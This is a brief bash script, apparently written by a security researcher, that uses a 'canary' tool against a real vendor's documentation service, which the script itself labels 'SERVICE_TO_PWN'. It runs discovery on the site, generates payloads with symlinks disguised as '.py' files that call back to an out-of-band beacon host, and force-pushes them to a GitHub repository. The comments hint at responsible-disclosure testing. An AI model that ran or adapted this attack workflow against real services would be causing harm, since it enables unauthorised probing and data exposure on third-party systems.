#!/bin/bash

BEACON="d5bjv6th4cmtuempmaigtzyr417qs4hd8.oast.me"
SERVICE_TO_PWN_DOCS="https://docs.snyk.io"

# poetry run canary generate --beacon $BEACON --format zip --output ~/Downloads/payloads.zip --symlink-ext ".py"

# poetry run canary generate -o output/test_all -b $BEACON --symlink-ext ".py"

# poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:rogera1337/responsible-disclosure-canary.git" --github-branch main -o /tmp/repo_test

poetry run canary discover --url $SERVICE_TO_PWN_DOCS --dry-run

poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:sdasdwfddfsfsd/docs.git" --github-branch main -o /tmp/repo_test_org

# poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:rogera1337/test-public.git" --github-branch main -o /tmp/repo_test_org

(cd /tmp/repo_test_org && git add . && git commit -m "update" && git push --force)